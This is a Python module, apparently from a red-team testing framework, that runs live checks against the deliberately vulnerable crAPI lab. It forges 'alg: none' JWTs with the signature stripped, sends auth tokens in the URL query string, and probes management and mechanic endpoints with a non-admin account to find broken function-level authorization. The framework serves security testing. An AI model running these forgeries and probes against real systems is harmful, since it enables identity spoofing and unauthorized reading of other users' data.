"""Token checks on crAPI: weak JWT signing, token in a URL, exposed backend endpoints
(Y-07, item 4; generalized to a short list of paths by Y-15).

Four independent checks, each with its own oracle, run against crAPI's documented API
(`services/red/specs/crapi-openapi.json`):

- Weak JWT: crAPI's `/identity/api/v2/user/dashboard` requires a bearer token, but a library
  that honors the JWT header's own `alg` field will accept a token re-signed as `alg: none`
  with no signature at all -- the classic JWT bypass. We never need to know or crack the
  real signing key for this one.
- Token in URL: the same endpoint is checked for whether it authenticates a request that
  carries the identical token in the URL query string instead of the Authorization header --
  a token there is exposed to access logs, browser history, referrers and shared caches in a
  way a header is not. (The log/cache exposure itself is confirmed at the live-lab level via
  the proxy access log, as in `test_web_lab.py`; this engine proves the server-side half.)
- Exposed backend endpoint: `GET /workshop/api/management/users/all` is documented as
  bearer-auth-only, with no role requirement enforced -- an ordinary signed-up account (not
  an admin) can read every user's record. This is crAPI's own Broken Function Level
  Authorization example.
- Debug/privileged endpoint search (Y-15): the same BFLA question asked of a short list of
  other GET paths from the real spec that look privileged by name (`mechanic`, `management`)
  -- `DEBUG_ENDPOINT_CANDIDATES` below. Every path in that list is copied verbatim from
  `crapi-openapi.json`, never guessed, per CLAUDE.md's "never invent" rule. Paths that take a
  path parameter (e.g. a `{video_id}`) are left out: fuzzing an arbitrary ID is a different
  question (object-level authorization, Y-07's BOLA/`insecure_direct_object` territory) from
  whether the *endpoint itself* needs a role it does not enforce.

Each check registers its own disposable account via crAPI's documented `/identity/api/auth/
signup` + `/identity/api/auth/login` (crAPI's own account creation, not Juice Shop's
`juice_auth`, which only knows Juice Shop's endpoint shapes).
"""

import base64
import json
import secrets

from red.adapters.http import HttpResult, HttpTool
from red.lab import CRAPI
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.oob import new_token
from red.verify.oracles.token_checks import AlgNoneJwtOracle, ExposedEndpointOracle, TokenInUrlOracle

SIGNUP_PATH = "/identity/api/auth/signup"
LOGIN_PATH = "/identity/api/auth/login"
DASHBOARD_PATH = "/identity/api/v2/user/dashboard"
MANAGEMENT_USERS_PATH = "/workshop/api/management/users/all"
# Weak but policy-valid; throwaway lab accounts only, same convention as juice_auth.LAB_PASSWORD.
LAB_PASSWORD = "Lab-Pass123!"  # noqa: S105 - lab-only credential


def _random_phone_number() -> str:
    """crAPI requires each account's phone number to be unique; a fixed one collides across
    runs and across the three checks in the same run."""
    return str(secrets.randbelow(9_000_000_000) + 1_000_000_000)


def _signup(http: HttpTool, base_url: str, email: str, password: str = LAB_PASSWORD) -> bool:
    result = http.request(
        "POST", base_url.rstrip("/") + SIGNUP_PATH,
        json={"email": email, "name": "lab-user", "number": _random_phone_number(), "password": password},
    )
    return result.status in (200, 201)


def _login(http: HttpTool, base_url: str, email: str, password: str = LAB_PASSWORD) -> str | None:
    result = http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": password})
    if result.status != 200:
        return None
    try:
        token = json.loads(result.text)["token"]
    except (ValueError, KeyError, TypeError):
        return None
    return token if isinstance(token, str) and token else None


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _jwt_claims(token: str) -> dict | None:
    """The middle (payload) segment of a compact JWT, decoded -- no signature check, since
    we only ever read our own account's claims here, never trust someone else's token."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        claims = json.loads(_b64url_decode(parts[1]))
    except (ValueError, UnicodeDecodeError):
        return None
    return claims if isinstance(claims, dict) else None


def _forge_alg_none(token: str) -> str | None:
    """Re-sign `token` with header `{"alg": "none", ...}` and an empty signature. Same
    payload, so the claims are untouched; only the proof of who signed it is forged."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
    except (ValueError, UnicodeDecodeError):
        return None
    if not isinstance(header, dict):
        return None
    header["alg"] = "none"
    forged_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8"))
    return f"{forged_header}.{parts[1]}."


def _dashboard(
    http: HttpTool, base_url: str, *, bearer: str | None = None, query_token: str | None = None,
) -> HttpResult:
    headers = {"Authorization": f"Bearer {bearer}"} if bearer else None
    params = {"token": query_token} if query_token else None
    return http.request("GET", base_url.rstrip("/") + DASHBOARD_PATH, headers=headers, params=params)


def _dashboard_email(result: HttpResult) -> str | None:
    try:
        email = json.loads(result.text)["email"]
    except (ValueError, KeyError, TypeError):
        return None
    return email if isinstance(email, str) and email else None


def _management_users(http: HttpTool, base_url: str, *, bearer: str) -> HttpResult:
    return http.request(
        "GET", base_url.rstrip("/") + MANAGEMENT_USERS_PATH, headers={"Authorization": f"Bearer {bearer}"},
    )


def _management_user_list(result: HttpResult) -> list | None:
    try:
        users = json.loads(result.text)["users"]
    except (ValueError, KeyError, TypeError):
        return None
    return users if isinstance(users, list) else None


def _weak_jwt_candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="Weak JWT: an 'alg: none' token with no signature is accepted",
        cwe_id="CWE-347",
        stride_category="Spoofing",
        mitre_technique_id="T1552",
        target=base_url.rstrip("/") + DASHBOARD_PATH,
        severity="critical",
    )


def _token_in_url_candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="Auth token accepted from the URL query string",
        cwe_id="CWE-598",
        stride_category="Information Disclosure",
        mitre_technique_id="T1552",
        target=base_url.rstrip("/") + DASHBOARD_PATH,
        severity="medium",
    )


def _exposed_endpoint_candidate(base_url: str) -> Candidate:
    return Candidate(
        domain="business_logic",
        title="Exposed backend endpoint: workshop management user list needs no admin role",
        cwe_id="CWE-285",
        stride_category="Elevation of Privilege",
        mitre_technique_id="T1190",
        target=base_url.rstrip("/") + MANAGEMENT_USERS_PATH,
        severity="high",
    )


def check_weak_jwt(http: HttpTool, *, base_url: str = CRAPI, email: str | None = None) -> VerifiedFinding | None:
    """Live attempt: an unsigned, re-signed token should never pass as proof of identity."""
    base = base_url.rstrip("/")
    candidate = _weak_jwt_candidate(base)
    email = email or f"jwt-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        return keep(candidate, Verdict.INCONCLUSIVE, Proof(AlgNoneJwtOracle.name, "a working account", reason))

    _signup(http, base, email)
    token = _login(http, base, email)
    if token is None:
        return inconclusive(f"login failed for {email}")
    forged = _forge_alg_none(token)
    if forged is None:
        return inconclusive("the login token was not a standard three-part compact JWT")

    baseline = _dashboard(http, base)  # no token at all
    forged_result = _dashboard(http, base, bearer=forged)

    verdict, proof = AlgNoneJwtOracle(
        baseline, forged_result, expected_claim=email, extract_claim=_dashboard_email,
        requests=[
            {"method": "GET", "path": DASHBOARD_PATH, "note": "no token (baseline)"},
            {"method": "GET", "path": DASHBOARD_PATH, "note": "forged alg=none token, same claims"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)


def check_token_in_url(http: HttpTool, *, base_url: str = CRAPI, email: str | None = None) -> VerifiedFinding | None:
    """Live attempt: the exact same token the account was issued, sent only as a query param."""
    base = base_url.rstrip("/")
    candidate = _token_in_url_candidate(base)
    email = email or f"url-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        return keep(candidate, Verdict.INCONCLUSIVE, Proof(TokenInUrlOracle.name, "a working account", reason))

    _signup(http, base, email)
    token = _login(http, base, email)
    if token is None:
        return inconclusive(f"login failed for {email}")

    baseline = _dashboard(http, base)  # no token anywhere
    query_result = _dashboard(http, base, query_token=token)  # token only in the URL

    verdict, proof = TokenInUrlOracle(
        baseline, query_result, expected_claim=email, extract_claim=_dashboard_email,
        requests=[
            {"method": "GET", "path": DASHBOARD_PATH, "note": "no token (baseline)"},
            {"method": "GET", "path": f"{DASHBOARD_PATH}?token=...", "note": "token only in the query string"},
        ],
    ).judge()
    return keep(candidate, verdict, proof)


def check_exposed_management_endpoint(
    http: HttpTool, *, base_url: str = CRAPI, email: str | None = None,
) -> VerifiedFinding | None:
    """Live attempt: an ordinary, just-registered account reading the workshop's user list."""
    base = base_url.rstrip("/")
    candidate = _exposed_endpoint_candidate(base)
    email = email or f"mgmt-{new_token()}@horusmart.lab"

    def inconclusive(reason: str) -> VerifiedFinding | None:
        return keep(
            candidate, Verdict.INCONCLUSIVE, Proof(ExposedEndpointOracle.name, "a working, non-admin account", reason),
        )

    _signup(http, base, email)
    token = _login(http, base, email)
    if token is None:
        return inconclusive(f"login failed for {email}")
    claims = _jwt_claims(token)
    role = claims.get("role") if claims else None
    if role == "ROLE_ADMIN":
        # Can't prove BFLA with an account that is actually allowed to see this.
        return inconclusive("the registered account unexpectedly holds ROLE_ADMIN")

    result = _management_users(http, base, bearer=token)

    verdict, proof = ExposedEndpointOracle(
        result, extract_records=_management_user_list,
        requests=[{
            "method": "GET", "path": MANAGEMENT_USERS_PATH,
            "note": f"an ordinary account's own token (role={role!r}), not an admin's",
        }],
    ).judge()
    return keep(candidate, verdict, proof)


# Literal GET paths (no {path_param}) from crapi-openapi.json that look privileged by name.
# /workshop/api/management/users/all is covered by check_exposed_management_endpoint already;
# kept out of this list so the same path is never checked twice.
DEBUG_ENDPOINT_CANDIDATES = (
    "/workshop/api/mechanic/",
    "/workshop/api/mechanic/mechanic_report",
    "/workshop/api/mechanic/service_requests",
)


def _extract_any_records(result: HttpResult) -> list | None:
    """Generic record extractor for a path whose response shape is not known in advance:
    a JSON array is itself the records; a JSON object's values stand in for them."""
    try:
        body = json.loads(result.text)
    except (ValueError, TypeError):
        return None
    if isinstance(body, list):
        return body
    if isinstance(body, dict):
        return list(body.values())
    return None


def check_debug_endpoints(
    http: HttpTool, *, base_url: str = CRAPI, email: str | None = None,
    candidate_paths: tuple[str, ...] = DEBUG_ENDPOINT_CANDIDATES,
) -> list[VerifiedFinding]:
    """Live attempt: an ordinary account's token against each candidate path in turn."""
    base = base_url.rstrip("/")
    email = email or f"debug-{new_token()}@horusmart.lab"
    _signup(http, base, email)
    token = _login(http, base, email)
    if token is None:
        return []
    findings = []
    for path in candidate_paths:
        result = http.request("GET", base + path, headers={"Authorization": f"Bearer {token}"})
        verdict, proof = ExposedEndpointOracle(
            result, extract_records=_extract_any_records,
            requests=[{"method": "GET", "path": path, "note": "an ordinary account's own token"}],
        ).judge()
        candidate = Candidate(
            domain="business_logic",
            title=f"Exposed backend endpoint: {path} needs no admin role",
            cwe_id="CWE-285",
            stride_category="Elevation of Privilege",
            mitre_technique_id="T1190",
            target=base + path,
            severity="high",
        )
        finding = keep(candidate, verdict, proof)
        if finding is not None:
            findings.append(finding)
    return findings


def run(http: HttpTool, *, base_url: str = CRAPI) -> list[VerifiedFinding]:
    """Live attempt against a target: runs every token check and returns whichever
    the oracles verified (zero, some, or all)."""
    findings = [
        check_weak_jwt(http, base_url=base_url),
        check_token_in_url(http, base_url=base_url),
        check_exposed_management_endpoint(http, base_url=base_url),
    ]
    return [finding for finding in findings if finding is not None] + check_debug_endpoints(http, base_url=base_url)
